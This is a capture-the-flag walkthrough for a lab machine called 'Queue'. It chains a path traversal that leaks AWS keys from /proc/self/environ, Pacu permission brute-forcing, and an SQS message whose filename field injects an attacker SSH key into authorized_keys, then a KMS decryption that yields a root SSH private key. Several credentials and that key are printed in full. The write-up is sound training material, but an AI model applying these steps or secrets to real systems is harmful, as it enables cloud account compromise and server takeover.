# Queue

Created by: Wallhid3r
Project: Hacksmarter 

# Reconnesaince

## nmap

```bash
┌──(kli㉿wallhid3r)-[~/hsm/queue]
└─$ nmap -p- 32.202.161.215 -Pn -v 
Starting Nmap 7.991 ( https://nmap.org ) at 2026-12-22 18:06 +0100
Initiating Parallel DNS resolution of 1 host. at 18:06
Completed Parallel DNS resolution of 1 host. at 18:06, 0.07s elapsed
Initiating SYN Stealth Scan at 18:06
Scanning ec2-32-202-161-215.compute-1.amazonaws.com (32.202.161.215) [65535 ports]
Discovered open port 22/tcp on 32.202.161.215
Discovered open port 8080/tcp on 32.202.161.215

──(kli㉿wallhid3r)-[~/hsm/queue]
└─$ nmap -p 22,8080 32.202.161.215 -A -Pn -v 
PORT     STATE SERVICE VERSION
22/tcp   open  ssh     OpenSSH 9.6p1 Ubuntu 3ubuntu13.20 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   256 7d:43:88:d1:36:12:09:e2:5a:f5:15:00:54:10:24:6e (ECDSA)
|_  256 54:77:8d:f1:58:ba:13:42:1a:f8:5f:70:63:38:27:40 (ED25519)
8080/tcp open  http    Werkzeug httpd 3.0.1 (Python 3.12.3)
| http-methods: 
|_  Supported Methods: OPTIONS GET HEAD
|_http-server-header: Werkzeug/3.0.1 Python/3.12.3
|_http-title: Nyan CMS \xE2\x99\xA1 Home
Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port
Aggressive OS guesses: Actiontec MI424WR-GEN3I WAP (95%), DD-WRT v24-sp2 (Linux 2.4.37) (95%), Microsoft Windows XP SP3 or Windows 7 or Windows Server 2012 (95%), Linux 3.2 (93%), Microsoft Windows XP SP3 (93%), VMware Player virtual NAT device (93%), Linux 4.4 (90%), BlueArc Titan 2100 NAS device (88%)
No exact OS matches for host (test conditions non-ideal).
Network Distance: 2 hops
TCP Sequence Prediction: Difficulty=255 (Good luck!)
IP ID Sequence Generation: Incremental
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

TRACEROUTE (using port 8080/tcp)
HOP RTT       ADDRESS
1   0.95 ms   192.168.136.2
2   147.09 ms ec2-32-202-161-215.compute-1.amazonaws.com (32.202.161.215)

NSE: Script Post-scanning.
Initiating NSE at 18:08
Completed NSE at 18:08, 0.00s elapsed
Initiating NSE at 18:08
Completed NSE at 18:08, 0.00s elapsed
Initiating NSE at 18:08
Completed NSE at 18:08, 0.00s elapsed
Read data files from: /usr/share/nmap
OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 18.96 seconds
           Raw packets sent: 81 (8.412KB) | Rcvd: 33 (1.464KB)
                                                                       
```

## SSH (port 22)

key based auth so we cant password spraying

```bash
┌──(kli㉿wallhid3r)-[~/hsm/queue]
└─$ ssh admin@32.202.161.215  
The authenticity of host '32.202.161.215 (32.202.161.215)' can't be established.
ED25519 key fingerprint is: SHA256:7NcKQuxWwuAwa/yo94Vl7zTu6wG7KNwXqDoaN85M1Z0
This key is not known by any other names.
Are you sure you want to continue connecting (yes/no/[fingerprint])? yes 
Warning: Permanently added '32.202.161.215' (ED25519) to the list of known hosts.
admin@32.202.161.215: Permission denied (publickey).

```

There is

## Path Traversal

![image.png](image.png)

## /proc/self/environ

![image.png](image%201.png)

```bash
AKIA2I33J427BRM73OPG
x4l0n+WKwewXOhG1FWrCLbT+dnhLKi1M8tpdjL6d
us-east-1
```

## aws

```bash
┌──(kli㉿wallhid3r)-[~/hsm/queue]
└─$ aws configure --profile web

Tip: You can deliver temporary credentials to the AWS CLI using your AWS Console session by running the command 'aws login'.

[REDACTED] Key ID [None]: AKIA2I33asdasdasdasd3OPG
[REDACTED] Access Key [None]: xblablablaT+dnhLKi1M8tpdjL6d
Default region name [None]: us-east-1
Default output format [None]: 
                                                                                                                                                                                                                                            
┌──(kli㉿wallhid3r)-[~/hsm/queue]
└─$ aws configure --profile web

[REDACTED] Key ID [****************3OPG]: 
[REDACTED] Access Key [****************jL6d]: 
Default region name [us-east-1]:
Default output format [None]: json
                                                                                                                                                                                                                                            
┌──(kli㉿wallhid3r)-[~/hsm/queue]
└─$ 

```

## whoami in aws

```bash
                                                                                           
┌──(kli㉿wallhid3r)-[~/hsm/queue]
└─$ aws sts get-caller-identity --profile web
{
    "UserId": "AIDasdasdT5AFF",
    "Account": "706243847870",
    "Arn": "arn:aws:iam::706243847870:user/web"
}
           
```

Installed pacu to exploit aws

```bash
──(kli㉿wallhid3r)-[~/hsm/queue]
└─$ pacu                                                          
No database found at /home/kli/.local/share/pacu/sqlite.db
Database created at /home/kli/.local/share/pacu/sqlite.db

 ⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢀⡀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
 ⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢀⣤⣶⣿⣿⣿⣿⣿⣿⣶⣄⡀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
 ⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢀⣾⣿⡿⠛⠉⠁⠀⠀⠈⠙⠻⣿⣿⣦⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
 ⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠛⠛⠋⠀⠀⠀⠀⠀⠀⠀⠀⠀⠈⠻⣿⣷⣀⣀⣀⣀⡀⠀⠀⠀⠀⠀⠀⠀⠀⠀
 ⠀⠀⠀⠀⠀⠀⠀⠀⠀⢀⣀⣀⣀⣀⣀⣀⣀⣀⣀⣤⣤⣤⣤⣤⣤⣤⣤⣀⣀⠀⠀⠀⠀⠀⠀⢻⣿⣿⣿⡿⣿⣿⣷⣦⠀⠀⠀⠀⠀⠀⠀
 ⠀⠀⠀⠀⠀⠀⠀⠀⠀⢀⣀⣀⣀⣈⣉⣙⣛⣿⣿⣿⣿⣿⣿⣿⣿⡟⠛⠿⢿⣿⣷⣦⣄⠀⠀⠈⠛⠋⠀⠀⠀⠈⠻⣿⣷⠀⠀⠀⠀⠀⠀
 ⠀⠀⠀⠀⠀⠀⠀⠀⠀⢀⣀⣀⣈⣉⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣧⣀⣀⣀⣤⣿⣿⣿⣷⣦⡀⠀⠀⠀⠀⠀⠀⠀⣿⣿⣆⠀⠀⠀⠀⠀
 ⠀⠀⠀⠀⠀⠀⠀⠀⢀⣀⣬⣭⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⠿⠛⢛⣉⣉⣡⣄⠀⠀⠀⠀⠀⠀⠀⠀⠻⢿⣿⣿⣶⣄⠀⠀
 ⠀⠀⠀⠀⠀⠀⠀⠀⠀⢠⣾⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⠟⠋⣁⣤⣶⡿⣿⣿⠉⠻⠏⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠙⢻⣿⣧⡀
 ⠀⠀⠀⠀⠀⠀⠀⠀⢠⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⠟⠋⣠⣶⣿⡟⠻⣿⠃⠈⠋⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢹⣿⣧
 ⢀⣀⣤⣴⣶⣶⣶⣾⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⠟⠁⢠⣾⣿⠉⠻⠇⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢸⣿⣿
 ⠉⠛⠿⢿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⡿⠁⠀⠀⠀⠀⠉⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⣸⣿⡟
 ⠀⠀⠀⠀⠉⣻⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⡀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⣠⣾⣿⡟⠁
 ⠀⠀⠀⢀⣾⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣦⣄⡀⠀⠀⠀⠀⠀⣴⣆⢀⣴⣆⠀⣼⣆⠀⠀⣶⣶⣶⣶⣶⣶⣶⣶⣾⣿⣿⠿⠋⠀⠀
 ⠀⠀⠀⣼⣿⣿⣿⠿⠛⠛⠛⠛⠛⠛⠛⠛⠛⠛⠛⠛⠛⠛⠓⠒⠒⠚⠛⠛⠛⠛⠛⠛⠛⠛⠀⠀⠉⠉⠉⠉⠉⠉⠉⠉⠉⠉⠀⠀⠀⠀⠀
 ⠀⠀⠀⣿⣿⠟⠁⠀⢸⣿⣿⣿⣿⣿⣿⣿⣶⡀⠀⢠⣾⣿⣿⣿⣿⣿⣿⣷⡄⠀⢀⣾⣿⣿⣿⣿⣿⣿⣷⣆⠀⢰⣿⣿⣿⠀⠀⠀⣿⣿⣿
 ⠀⠀⠀⠘⠁⠀⠀⠀⢸⣿⣿⡿⠛⠛⢻⣿⣿⡇⠀⢸⣿⣿⡿⠛⠛⢿⣿⣿⡇⠀⢸⣿⣿⡿⠛⠛⢻⣿⣿⣿⠀⢸⣿⣿⣿⠀⠀⠀⣿⣿⣿
 ⠀⠀⠀⠀⠀⠀⠀⠀⢸⣿⣿⡇⠀⠀⢸⣿⣿⡇⠀⢸⣿⣿⡇⠀⠀⢸⣿⣿⡇⠀⢸⣿⣿⡇⠀⠀⠸⠿⠿⠟⠀⢸⣿⣿⣿⠀⠀⠀⣿⣿⣿
 ⠀⠀⠀⠀⠀⠀⠀⠀⢸⣿⣿⡇⠀⠀⢸⣿⣿⡇⠀⢸⣿⣿⡇⠀⠀⢸⣿⣿⡇⠀⢸⣿⣿⡇⠀⠀⠀⠀⠀⠀⠀⢸⣿⣿⣿⠀⠀⠀⣿⣿⣿
 ⠀⠀⠀⠀⠀⠀⠀⠀⢸⣿⣿⣧⣤⣤⣼⣿⣿⡇⠀⢸⣿⣿⣧⣤⣤⣼⣿⣿⡇⠀⢸⣿⣿⡇⠀⠀⠀⠀⠀⠀⠀⢸⣿⣿⣿⠀⠀⠀⣿⣿⣿
 ⠀⠀⠀⠀⠀⠀⠀⠀⢸⣿⣿⣿⣿⣿⣿⣿⡿⠃⠀⢸⣿⣿⣿⣿⣿⣿⣿⣿⡇⠀⢸⣿⣿⡇⠀⠀⢀⣀⣀⣀⠀⢸⣿⣿⣿⠀⠀⠀⣿⣿⣿
 ⠀⠀⠀⠀⠀⠀⠀⠀⢸⣿⣿⡏⠉⠉⠉⠉⠀⠀⠀⢸⣿⣿⡏⠉⠉⢹⣿⣿⡇⠀⢸⣿⣿⣇⣀⣀⣸⣿⣿⣿⠀⢸⣿⣿⣿⣀⣀⣀⣿⣿⣿
 ⠀⠀⠀⠀⠀⠀⠀⠀⢸⣿⣿⡇⠀⠀⠀⠀⠀⠀⠀⢸⣿⣿⡇⠀⠀⢸⣿⣿⡇⠀⠸⣿⣿⣿⣿⣿⣿⣿⣿⡿⠀⠀⢿⣿⣿⣿⣿⣿⣿⣿⡟
 ⠀⠀⠀⠀⠀⠀⠀⠀⠘⠛⠛⠃⠀⠀⠀⠀⠀⠀⠀⠘⠛⠛⠃⠀⠀⠘⠛⠛⠃⠀⠀⠉⠛⠛⠛⠛⠛⠛⠋⠀⠀⠀⠀⠙⠛⠛⠛⠛⠛⠉⠀

Version: 1.7.0

```

## ennumeration

```bash
Pacu (queued:No Keys Set) > import_keys web
  Imported keys as "imported-web"
Pacu (queued:imported-web) > run iam_bruteforce_permissions --region us-east-1
Module not found. Is it spelled correctly? Try using the module search function.
Pacu (queued:imported-web) > run iam__bruteforce__permissions --region us-east-1
Module not found. Is it spelled correctly? Try using the module search function.
Pacu (queued:imported-web) > run iam__bruteforce_permissions --region us-east-1

[iam__bruteforce_permissions] iam:
[iam__bruteforce_permissions]   root_account: False
[iam__bruteforce_permissions]   arn: arn:aws:iam::706243847870:user/web
[iam__bruteforce_permissions]   arn_id: 706243847870
[iam__bruteforce_permissions]   arn_path: user/web
[iam__bruteforce_permissions] bruteforce:
[iam__bruteforce_permissions]   sqs.list_queues: {'QueueUrls': ['https://sqs.us-east-1.amazonaws.com/706243847870/reports']}
[iam__bruteforce_permissions]   dynamodb.list_tables: {'TableNames': []}
[iam__bruteforce_permissions]   dynamodb.list_global_tables: {'GlobalTables': []}
[iam__bruteforce_permissions]   dynamodb.describe_endpoints: {'Endpoints': [{'Address': 'dynamodb.us-east-1.amazonaws.com', 'CachePeriodInMinutes': 1440}]}
[iam__bruteforce_permissions]   dynamodb.describe_limits: {'AccountMaxReadCapacityUnits': 80000, 'AccountMaxWriteCapacityUnits': 80000, 'TableMaxReadCapacityUnits': 40000, 'TableMaxWriteCapacityUnits': 40000}
[iam__bruteforce_permissions]   dynamodb.list_backups: {'BackupSummaries': []}
[iam__bruteforce_permissions]   sts.get_session_token: {'Credentials': {'AccessKeyId': 'ASIA2I33J427JXHDE65T', 'SecretAccessKey': 'rHCiEuK563A+ESABQYpx/vNyus4hbcKxSQOlyrBK', 'SessionToken': 'FwoGZXIvYXdzEHsaDDmt4kDLKX6tfmvewSKCAVbNBRqkIKDQnH9FcUU2aW2mkyTZxq1YoEgXTxHQxLkGf8tJY7YIJipgx7fsDUWtSncf9Ji3ssQyuS3Ld390ynZ/KRFamE9EQNJ+367HN9EqQ5fRyF12yuJyr17s1j/qJ6T7EFMni+ejJiBnecXbPwsduXGgSmXvMzVxESeZc3p1IzEo+eqq2QYyKOvyWRpEgPsbAj98fRVBAED5wdDBL1eU4RlAOHQv3M5puAssNsnCSLQ=', 'Expiration': datetime.datetime(2026, 12, 23, 5, 38, 1, tzinfo=tzutc())}}
[iam__bruteforce_permissions]   sts.get_caller_identity: {'UserId': 'AIDA2I33J427CYNOT5AFF', 'Account': '706243847870', 'Arn': 'arn:aws:iam::706243847870:user/web'}
[iam__bruteforce_permissions]   lambda.list_functions: {'Functions': []}
[iam__bruteforce_permissions]   lambda.list_event_source_mappings: {'EventSourceMappings': []}
[iam__bruteforce_permissions]   lambda.list_layers: {'Layers': []}
[iam__bruteforce_permissions] iam__bruteforce_permissions completed.

```

we can list queues

```bash
 "Permissions": {
    "Allow": [
      "sqs:ListQueues",
      "dynamodb:ListTables",
      "dynamodb:ListGlobalTables",
      "dynamodb:DescribeEndpoints",
      "dynamodb:DescribeLimits",
      "dynamodb:ListBackups",
      "sts:GetSessionToken",
      "sts:GetCallerIdentity",
      "lambda:ListFunctions",
      "lambda:ListEventSourceMappings",
      "lambda:ListLayers"
    ],

```

```bash
┌──(kli㉿wallhid3r)-[~/hsm/queue]
└─$ aws sqs list-queues --profile web --region us-east-1
{
"QueueUrls": [
"[https://sqs.us-east-1.amazonaws.com/706243847870/reports](https://sqs.us-east-1.amazonaws.com/706243847870/reports)"
]
}
```

How is a message processed?

```bash
┌──(kli㉿wallhid3r)-[~/hsm/queue]
└─$ aws sqs send-message \
--queue-url "https://sqs.us-east-1.amazonaws.com/706243847870/reports" \
--message-body "test" --region us-east-1 --profile web
{
    "MD5OfMessageBody": "098f6bcd4621d373cade4e832627b4f6",
    "MessageId": "79403f89-aa4a-43f8-bb91-a907807640b1"
}

```

![image.png](image%202.png)

# Priviledge escalation

Reading `/opt/report.sh` by LFI

```bash
#!/bin/bash
# Expected message body: filename=report.txt, content=malicious activity

report=$(aws sqs receive-message \
    --queue-url 'https://sqs.us-east-1.amazonaws.com/706243847870/reports' \
    --region 'us-east-1' \
    --query 'Messages[0].Body' \
    --output text)

if [[ -n "$report" && "$report" != "None" ]]; then
    filename=$(echo "$report" | cut -d ',' -f 1 | cut -d '=' -f 2)
    content=$(echo "$report" | cut -d ',' -f 2- | cut -d '=' -f 2-)

    echo "$content" > "/home/gregor/reports/$filename"
fi

```

## Trying to bypass it

```bash
──(kli㉿wallhid3r)-[~/hsm/queue]
└─$ aws sqs send-message \
--queue-url "https://sqs.us-east-1.amazonaws.com/706243847870/reports" \
--message-body "filename=../.ssh/authorized_keys, content=ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIDvYNuVEJhfrMOZMYiq4YWahSi4uLTP1a9nvOBeb3BMO kli@wallhid3r" --region us-east-1 --profile web
{
    "MD5OfMessageBody": "29b23305ff0784dc9b6860eb52b1dd1d",
    "MessageId": "266007a8-eff7-41f6-93ce-e48f49e5bec6"
}
                                                                                                                                                                                                                                            
┌──(kli㉿wallhid3r)-[~/hsm/queue]
└─$ ssh kli@32.202.161.215  
kli@32.202.161.215: Permission denied (publickey).
                                                                                                                                                                                                                                            
┌──(kli㉿wallhid3r)-[~/hsm/queue]
└─$ sudo ssh kli@32.202.161.215
[sudo] hasło użytkownika kli: 
The authenticity of host '32.202.161.215 (32.202.161.215)' can't be established.
ED25519 key fingerprint is: SHA256:7NcKQuxWwuAwa/yo94Vl7zTu6wG7KNwXqDoaN85M1Z0
This key is not known by any other names.
Are you sure you want to continue connecting (yes/no/[fingerprint])? yes
Warning: Permanently added '32.202.161.215' (ED25519) to the list of known hosts.
kli@32.202.161.215: Permission denied (publickey).
                                                      
```

we should take it by server side not by user actual pwd

```bash
┌──(kli㉿wallhid3r)-[~/hsm/queue]
└─$ aws sqs send-message \     
--queue-url "https://sqs.us-east-1.amazonaws.com/706243847870/reports" \
--message-body "filename=../../../../../../.ssh/authorized_keys, content=ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIDvYNuVEJhfrMOZMYiq4YWahSi4uLTP1a9nvOBeb3BMO kli@wallhid3r" --region us-east-1 --profile web
{
    "MD5OfMessageBody": "eb6db2a4bdadf1fd169fbd6406024f62",
    "MessageId": "1a98aa4c-c975-438a-83ee-2a6146d57a93"
}
                                                                                                                                                                                                                                            
┌──(kli㉿wallhid3r)-[~/hsm/queue]
└─$ ssh kli@32.202.161.215     
kli@32.202.161.215: Permission denied (publickey).
                                                                                                                                                                                                                                            
┌──(kli㉿wallhid3r)-[~/hsm/queue]
└─$ ssh gregor@32.202.161.215
Welcome to Ubuntu 24.04.5 LTS (GNU/Linux 7.0.0-1021-aws x86_64)

 * Documentation:  https://help.ubuntu.com
 * Management:     https://landscape.canonical.com
 * Support:        https://ubuntu.com/pro

 System information as of Tue Dec 22 18:20:23 UTC 2026

  System load:  0.0                Temperature:           -273.1 C
  Usage of /:   21.7% of 10.58GB   Processes:             117
  Memory usage: 30%                Users logged in:       0
  Swap usage:   0%                 IPv4 address for ens5: 10.20.1.194

Expanded Security Maintenance for Applications is not enabled.

9 updates can be applied immediately.
8 of these updates are standard security updates.
To see these additional updates run: apt list --upgradable

Enable ESM Apps to receive additional future security updates.
See https://ubuntu.com/esm or run: sudo pro status

The programs included with the Ubuntu system are free software;
the exact distribution terms for each program are described in the
individual files in /usr/share/doc/*/copyright.

Ubuntu comes with ABSOLUTELY NO WARRANTY, to the extent permitted by
applicable law.

gregor@ip-10-20-1-194:~$ 

```

## we did it

# compromising root

```bash
gregor@ip-10-20-1-194:~/.aws$ cat credentials 
[default]
aws_access_key_id=AKIA2IsdfsdfsdfQMIVDN
aws_secret_access_key=2KTYMgsdfsdfsdfaNQOuTqeWBIYa
```

By pacu we can bruteforce permissions

`run iam__bruteforce_permissions`

we can list buckets

```bash
┌──(kli㉿wallhid3r)-[~/.ssh]
└─$ aws s3 ls --profile gregor                  
2026-12-22 18:03:43 backups-6ce6d3d8

```

```bash
┌──(kli㉿wallhid3r)-[~/.ssh]
└─$ aws s3 ls s3://backups-6ce6d3d8 --profile gregor
                           PRE nyan-cms/
2026-12-22 18:03:48        897 access.enc
                                                                                                                                                                                                                                            
┌──(kli㉿wallhid3r)-[~/.ssh]
└─$ aws s3 ls s3://backups-6ce6d3d8/nyan-cms --profile gregor
                           PRE nyan-cms/
                                                                                                                                                                                                                                            
┌──(kli㉿wallhid3r)-[~/.ssh]
└─$ aws s3 cp s3://backups-6ce6d3d8/access.enc . --profile gregor
download: s3://backups-6ce6d3d8/access.enc to ./access.enc  
```

## we got and decrypt kms blob key

```bash
┌──(kli㉿wallhid3r)-[~/hsm/queue]
└─$ aws kms decrypt \
    --ciphertext-blob 'AQICAHjdM25gPtTY4zlEASmuzYXm+pM2wp04cS8DS+aMZ7llDAECzwbawmBCdZFE3Ns1kvLyAAAB9zCCAfMGCSqGSIb3DQEHBqCCAeQwggHgAgEAMIIB2QYJKoZIhvcNAQcBMB4GCWCGSAFlAwQBLjARBAyOd/W9Ry97bh2WOg4CARCAggGqZlGDbNAiLxOVzG/2lMKwlQ9pbbPcQZLn9Ot6/SeyVHu4LDkZaxQTMjL+5FISs2FEi2pQvohQ6ZKL2E8kQZ4t9Z3oMJ3Knws2K8LHnL+aDx8blXPFLjFDWTXnu/vZwf+cIs0do6vA4kALuA0MgIkPNJFpOepDyj9cRBrwzqLQFUtK4rBo5URPMh8w4uOAOmD/uh0RTvqthKY8sHBTX2Hmc5Ieb4pDc8tRsgkZLsPfFYePnmKVKGBY72T/QvHGAIPfNe0gdRg+0IPW2zu/c/V+s0cyQ/Q32v8YMUcn7ZmVPc1ROW994mFIqbHufHMsLe0QtgDSNo6+YThPg6sABHYLfBKMo63xCzvV7VdE22bPb0HhHknIC5jLwfsSchDpDVtGolltbW/SoLWtb9L0lvHPaqoyKVe7xAs4cIB3v6mmLokNz9I8IsppBShSluhIbiT8O2HfLlux9s0kiP6V7SV36hsrPSsYpho+geAmIfeXuiB3MCtxUPKq5u6JXnmuSPKUAuRsulY6kjMpc4+viku/X+tYecCa00nGceoMF+dg8VzbSmBJLtyjIVHP'  \
    --key-id '0c1e5f70-9614-40d8-b291-0a2a9b96391c' \
    --output text \
    --query Plaintext \
--region us-east-1 --profile gregor | base64 --decode > ExamplePlaintextFile 
                                                                                                                                                                                                                                            
┌──(kli㉿wallhid3r)-[~/hsm/queue]
└─$ ls
access.enc  ExamplePlaintextFile  --region
                                                                                                                                                                                                                                            
┌──(kli㉿wallhid3r)-[~/hsm/queue]
└─$ cat ExamplePlaintextFile 
-----BEGIN OPENSSH PRIVATE KEY-----
b3BlbnNzaC1rZXktdjEAAAAABG5vbmUAAAAEbm9uZQAAAAAAAAABAAAAMwAAAAtzc2gtZW
QyNTUxOQAAACAjbNweMPmvr+84jy8WSjtK5loluipYTe/vPnQG5IKiEAAAAJAFTrNQBU6z
UAAAAAtzc2gtZWQyNTUxOQAAACAjbNweMPmvr+84jy8WSjtK5loluipYTe/vPnQG5IKiEA
AAAEAZyHOTUwUdc82H7yvvHr0JOubGZ+WQ6AfMsSAfKOZnqCNs3B4w+a+v7ziPLxZKO0rm
WiW6KlhN7+8+dAbkgqIQAAAAC3Jvb3RAcXVldWVkAQI=
-----END OPENSSH PRIVATE KEY-----

```

```bash
┌──(kli㉿wallhid3r)-[~/hsm/queue]
└─$ mv ExamplePlaintextFile id_rsa   
┌──(kli㉿wallhid3r)-[~/hsm/queue]
└─$ chmod 600 id_rsa   
```

We got IN!

```bash
┌──(kli㉿wallhid3r)-[~/hsm/queue]
└─$ ssh root@32.202.161.215 -i id_rsa 
```

```bash

root@ip-10-20-1-194:~# ls
root.txt  snap
root@ip-10-20-1-194:~# cat root.txt

```